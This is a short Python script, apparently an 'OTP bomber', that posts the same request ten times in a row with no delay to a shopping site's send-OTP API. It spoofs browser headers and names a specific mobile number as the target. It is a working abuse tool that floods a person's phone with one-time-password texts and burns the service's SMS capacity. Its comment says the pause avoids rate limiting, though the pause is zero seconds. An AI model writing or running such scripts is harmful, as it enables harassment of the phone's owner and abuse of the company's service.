import requests
import time

url = "https://api.xpressbaazaar.com/api/send-otp-new"

headers = {
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Connection": "keep-alive",
    "Content-Type": "application/json",
    "Origin": "https://xpressbaazaar.com",
    "Referer": "https://xpressbaazaar.com/",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/147.0.0.0 Safari/537.36"
}

payload = {
    "mobile_number": "9453658871"
    
}

for i in range(10):
    try:
        response = requests.post(url, headers=headers, json=payload)
        print(f"{i+1} -> Status: {response.status_code}, Response: {response.text}")
    except Exception as e:
        print(f"{i+1} -> Error: {e}")

    time.sleep(0)  # ⚠️ avoid rate limit (adjust if needed)